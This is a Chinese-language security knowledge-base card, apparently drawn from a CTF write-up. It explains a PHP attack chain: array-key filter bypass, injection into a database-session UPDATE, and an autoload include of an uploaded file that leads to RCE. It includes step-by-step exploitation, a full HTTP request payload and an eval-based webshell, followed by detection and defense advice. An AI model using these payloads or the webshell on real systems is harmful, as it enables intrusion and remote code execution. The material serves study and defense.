---
id: web-generic-sqli-php-escape-array-key-serialize-session-update-injection
title: PHP 递归 escape 只过滤数组值不过滤键：POST 数组语法把引号塞进 HTTP_USER_AGENT 键，serialize 键名原样进 SQL 做数据库 session 的 UPDATE 单行注入改写 data
type: scenario
domain: web
path: web/generic/sqli
technique: php-escape-array-key-serialize-session-update-injection
tags:
- web
- php
- sqli
- waf-bypass
- array-key
- serialize
- session
- update-injection
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1394
  verified_at: '2026-12-19T20:51:08+08:00'
  notes: 已对照原文与 5 张截图核对：escape 递归 str_replace 只处理值不处理键、arg() 先 REQUEST 后 SERVER、POST 数组语法 HTTP_USER_AGENT[...] 控键、serialize 键原样进串、UPDATE dbsession SET data 单行注入（Burp 响应回显 UPDATE 语句）、注入 payload ',data='cy|O:32:"<文件名>":1:{...}';#、spl_autoload inner_autoload 目录含 GET 的 s 参数、上传随机名 .php 与 .htaccess php_flag engine off 仅限直接请求、带 s=img/upload 触发 include 得 shell 均与原文/截图一致；小修正：利用步骤与 PoC 中触发 URL 补全为原文的 /main/upload?c=main&a=upload&s=img/upload 并同步 staging 草稿；卡内无比赛名/题目名/队伍名/作者名/来源 URL/文章 ID/靶机域名/flag 值；domain=web 与 path 首段一致；原文未声明受影响版本，未填 affected_versions 正确；dedup duplicate 仅自身，related 的 DB session 反斜杠长度错位覆盖、cookie 类等非同链。
url: /docs/web/generic/sqli/web-generic-sqli-php-escape-array-key-serialize-session-update-injection/
draft: false
kb_aliases:
- escape 不过滤数组键
- POST 数组键 绕过 escape
- HTTP_USER_AGENT['...']=1
- serialize 键名 SQL 注入
- dbsession UPDATE 注入 写 data
- 数组键 绕过引号过滤 WAF
---

## 一句话结论

应用先对 `$_REQUEST/$_POST/$_GET/$_SERVER` 递归 `escape()`（`str_replace` 掉 `'`、`\`、`(`、`)`）但只替换数组“值”、不碰数组“键”；又因 `arg('HTTP_USER_AGENT')` 优先取 `$_REQUEST`，攻击者在 POST 体里用数组语法 `HTTP_USER_AGENT['<key>']=1` 就能把带引号的字符串变成 `$_SERVER['HTTP_USER_AGENT']` 数组的键——`serialize($session)` 会把数组键**原样**写进序列化串，该串随后拼进数据库 session 的 `UPDATE dbsession SET data='...'`，用键里的 `',data='<新值>';#` 闭合引号做单行 UPDATE 注入，把 `data` 改成 `cy|O:32:"<上传文件名>":1:{...}`；PHP 原生 session 解码对 `O:` 未知类触发 `spl_autoload`，配合 `s=img/upload` 把加载目录指向上传目录，`include` 上传的随机名 shell 即 RCE。

## 原理

- **escape 只改值不改键**：递归函数形如 `function escape(&$arg){ if(is_array($arg)){ foreach($arg as &$value) escape($value); } else { $arg = str_replace(["'",'\\','(',')'], ["‘",'\\\\','（','）'], $arg); } }`——`foreach` 拿的是每个**值**的引用，`str_replace` 只作用于叶子值；数组的键（key）从不经过滤，带 `'`、`;`、`#`、`|` 的键会原封不动存活。
- **arg() 的取值顺序可被 POST 劫持**：`if (isset($_REQUEST[$name])) $arg = $_REQUEST[$name]; elseif (isset($_SERVER[$name])) $arg = $_SERVER[$name]; else $arg = $default;`。代码本意是 `arg('HTTP_USER_AGENT')` 从 `$_SERVER` 取请求头，但 `$_REQUEST` 默认包含 `$_POST`（variables_order 含 P）；POST 体里写 `HTTP_USER_AGENT[...]=1` 时 `$_REQUEST['HTTP_USER_AGENT']` 存在且为数组，`arg()` 直接返回它。
- **PHP POST 数组语法**：`a[key]=v` 会把 `$_POST['a']` 解析成数组，键可含任意字符（引号、分号、井号都没问题）。于是“只能从 HTTP 头拿”的 User-Agent 实际上变成了攻击者完全可控的数组。
- **serialize 把键当数据写出**：登录处 `$username=arg('username'); $password=arg('password'); $ip=arg('REMOTE_ADDR'); $userAgent=arg('HTTP_USER_AGENT'); $session = new Session($res[0]["id"],time(),$ip,$userAgent); $_SESSION['data'] = serialize($session); $_SESSION['username'] = $username;`。当 `$userAgent` 是数组（`a:1:{s:LEN:"<KEY>";s:1:"1";}`）时，`serialize($session)` 的输出里直接内嵌 `... " Session userAgent";a:1:{s:<LEN>:"<KEY>";s:1:"1";} ...`，键的字节（含 `'`）成为序列化串的一部分。
- **数据库 session 的 UPDATE 字符串拼接**：`$_SESSION` 被自定义 DB session 处理器存进 `dbsession` 表（形如 `data|s:N:"...";username|s:..:"..."` 的 `key|serialized` 串），写入时把整串直接拼进 `UPDATE dbsession SET data = '<串>' WHERE sessionid = '<id>'`。
- **单行 UPDATE 注入**：把 `$userAgent` 的键设为 `',data='<新值>';#` 后，SQL 变成
  `UPDATE dbsession SET data = '<注入前内容>s:<LEN>:"',data='<新值>';#<剩余原串>' WHERE sessionid='<id>'`
  第一个 `'` 闭合原字面量，`, data='<新值>'` 追加**同一个 SET 子句里的第二个赋值**，`;` 结束语句，`#` 注释掉后面的尾巴；MySQL 同一 UPDATE 中同一列被赋值两次时以后者为准 ⇒ `data` 列被改为 `<新值>`。不需要多行/堆叠查询，只要单条 UPDATE 能注入成多赋值即可。
- **用 session 数据触发 autoload 落地**：`<新值>` 取 `cy|O:32:"<上传后的 32 位随机文件名>":1:{s:1:"a";s:3:"111";}`。PHP 默认 `php` session 处理器按 `键|序列化值` 解码，`cy` 的值是一个 `O:32:"<文件名>"` 对象——类未定义，而 PHP **原生 session 解码的 `unserialize` 不带 allowed_classes 限制**，会对未定义类触发 autoloader；`spl_autoload_register('inner_autoload')` 的目录列表含 `$__custom`（直接来自 `$_GET['s']`），把 `s=img/upload` 置上后，`include APP_DIR/img/upload/<文件名>.php` 命中事先上传的随机名 PHP 文件并执行。上传目录 `.htaccess` 的 `php_flag engine off` 只影响“直接请求该目录 .php”的解析，`include` 进来照常当 PHP 执行。（`inner_autoload` 的目录/enum 细节见关联卡。）

## 触发条件

- PHP 应用在入口对所有超全局做递归 `str_replace`/`escape` 类过滤，但**只处理值不处理数组键**；
- 某个本应是标量（如 User-Agent/Referer 等请求头）的值由 `arg()` 类函数取得，且该函数先查 `$_REQUEST`/`$_POST` 再查 `$_SERVER`（或直接用 `$_POST` 覆盖 `$_SERVER` 同名键）——于是可以用 POST 数组语法把它变成数组并控制键；
- 该值被放进 `serialize()` 的对象/数组并写入会话；会话数据落库（自定义 DB session handler），写入 SQL 时未参数化、直接字符串拼接 `UPDATE ... SET data = '...'`；
- 会话解码为 PHP 默认 `php` 处理器（`key|serialized`），原生 unserialize 会为未知类名触发 autoload；
- 存在 `spl_autoload_register` 自定义加载器，其搜索目录含请求可控参数；上传接口允许 `.php`（随机改名）且攻击者能得到文件名/可枚举；随机文件名本身是合法类名（纯字母数字）；
- 若只想拿 SQL 注入改库内其它数据，则只需前 4 条。

## 利用步骤

1. 源码审计：定位 `escape()` 实现（`foreach ... as &$value` 只处理值）、`arg()` 的 `$_REQUEST` 优先顺序、`serialize($session)` 写入 `$_SESSION` 的位置、DB session 的 UPDATE 写法、`inner_autoload` 目录及 `s` 参数、上传目录与随机命名规则。
2. 注册并登录普通账号；上传一个 PHP 文件（内容如 `<?php echo 'DONE!!'; eval($_COOKIE['hh']);`），从响应拿到随机文件名（去掉 `.php` 即类名，32 位字母数字）。
3. 本地/回显验证键注入：`POST /main/login`，body 里发 `username=a&password=123456&HTTP_USER_AGENT['cy|O:32:"<32位文件名>":1:{s:1:"a";s:3:"111";}';#]=1`；可在源码/数据库里观察 `dbsession.data` 是否变成注入值（有的环境会在页面/调试里回显 UPDATE 语句）。
4. 正式 payload（URL 编码后提交）：`username=a&password=123456&HTTP_USER_AGENT[',data='cy|O:32:"<32位文件名>":1:{s:1:"a";s:3:"111";}';#]=1`。登录时 UPDATE 被注入为 `SET data='<前缀>', data='cy|O:32:"<文件名>":1:{s:1:"a";s:3:"111";}';# ...`，`data` 列被改掉。
5. 用例 4 建立的会话（同一 PHPSESSID）访问任意会 `session_start()` 的页面并带上 `s=img/upload`（如 `/main/upload?c=main&a=upload&s=img/upload`）：session 解码 `cy|O:32:"<文件名>"` → 未知类 → `inner_autoload('<文件名>')` → include `APP_DIR/img/upload/<文件名>.php` → 上传 shell 执行（之后可能 Class not found 报错，不影响已执行代码）。
6. 用 shell 读 flag。

## PoC

```http
POST /main/login HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<你的会话>

username=a&password=123456&HTTP_USER_AGENT[',data='cy|O:32:"<32位随机文件名>":1:{s:1:"a";s:3:"111";}';#]=1
```

```text
# 注入前拼出的 SQL（示意）：
#   UPDATE dbsession SET data = 'data|s:171:"O:7:"Session":4:{...s:18:" Session userAgent";a:1:{s:84:"<KEY>";s:1:"1";}...}"'
# KEY = ',data='cy|O:32:"<文件名>":1:{s:1:"a";s:3:"111";}';#
# 注入后：
#   UPDATE dbsession SET data = '...prefix...', data='cy|O:32:"<文件名>":1:{s:1:"a";s:3:"111";}';#...' WHERE sessionid='<id>'
# 同一 UPDATE 后一个 data 赋值生效 → data 列 = cy|O:32:"<文件名>":1:{s:1:"a";s:3:"111";}
#
# 下一步：带 s=img/upload 访问 /main/upload?c=main&a=upload&s=img/upload（同一 PHPSESSID）
#   session_decode: key "cy" 的值 = O:32:"<文件名>" → 未知类触发 spl_autoload → inner_autoload('<文件名>')
#   → include APP_DIR/img/upload/<文件名>.php → shell 执行
```

```php
<?php
// 上传的随机名文件内容（示例）
echo 'DONE!!';
eval($_COOKIE['hh']);
exit;
```

## 变体与关联

- 关联：[[web-php-file-inclusion-autoload-string-classname-dynamic-static-call-dir-include]]（同一套 `spl_autoload_register('inner_autoload')` + `$_GET['s']` 可控目录 include 上传文件机制的不同触发变体：allowed_classes 下反序列化出字符串类名 + `$var::method()` 动态静态调用触发；本卡是原生 session 解码 `O:` 未知类触发）、[[web-php-deserialization-session-db-update-escape-length-desync-key-overwrite]]（同目标“DB session UPDATE 注入写 data”的另一机制：反斜杠翻倍 + SQL 字面量还原致 `s:N` 长度错位吞字符 + 用户名 `;data|` 重复键覆盖）、[[web-generic-sqli-php-arr2sql-array-key-update-injection]]（PHP 数组键未转义进 UPDATE 列名）、[[web-generic-sqli-php-array-filter-walk-recursive-unfiltered]]（数组过滤器回调写错导致 addslashes 失效 + serialize 后拼接 SQL）。
- 关联：[[web-php-deserialization-joomla-db-session-unserialize]]（DB session 表 data 注入触发反序列化）、[[web-php-rce-spl-autoload-direct-include-inc-webshell]]、[[web-php-file-inclusion-autoload-classname-traversal-include]]。
- 变体：`escape()` 漏键的通路不限于 `HTTP_USER_AGENT`——任何会进 `serialize()` 的数组（cookie、Referer、头像数组、参数数组等）都可；POST 可覆盖的“头字段”也不限 User-Agent；`serialize()` 的键位置出现在串首/串尾时，payload 的引号闭合长度相应调整。
- 变体：若 session 用 `php_serialize`（整个 `serialize($_SESSION)`），同样能从键注入 SQL；若 session 写的是文件而非 DB，则不存在 UPDATE 注入，但可由其它通道（上传、伪造 cookie）写 session 数据。
- 边界：PHP 8 的 `str_replace` 语义不变（数组值仍被处理、键不动；`foreach as &$value` 依旧不碰键）；DB session 若用预处理/转义/参数绑定则注入不成立；`unserialize` 若显式 `allowed_classes=>false` 或有类名校验，则 `O:` 不触发加载；上传文件需落在 autoload 目录且文件名是合法类名。

## 检测与防御

- 检测：审计递归过滤函数是否处理 keys（代码里看 `foreach`/`array_walk` 是否只对 value 做 replace）；对同时出现在 `$_POST` 与 `$_SERVER` 同名键的请求（如 `HTTP_USER_AGENT[...]`）打点；SQL 监控里出现 `UPDATE ... SET data=..., data=...` 的重复赋值或多语句尾随；session 解密后出现未知键（如 `cy`）或 `O:` 类名对应上传文件名；请求带 `s=...` 目录片段后紧跟 `Class '...' not found` 报错。
- 防御：过滤/转义对数组键与值一视同仁（或直接拒绝数组形态的请求头参数）；`arg()` 取头只查 `$_SERVER`、不让 POST 覆盖；会话数据写库一律参数化查询/预处理；PHP autoload 搜索目录禁止用户可控参数、类名白名单，`unserialize` 用 `allowed_classes=>false` 或固定类列表；上传目录禁止 PHP 执行并移出 autoload 搜索路径，上传文件重命名为非类名字符；session 数据加 HMAC 完整性校验。
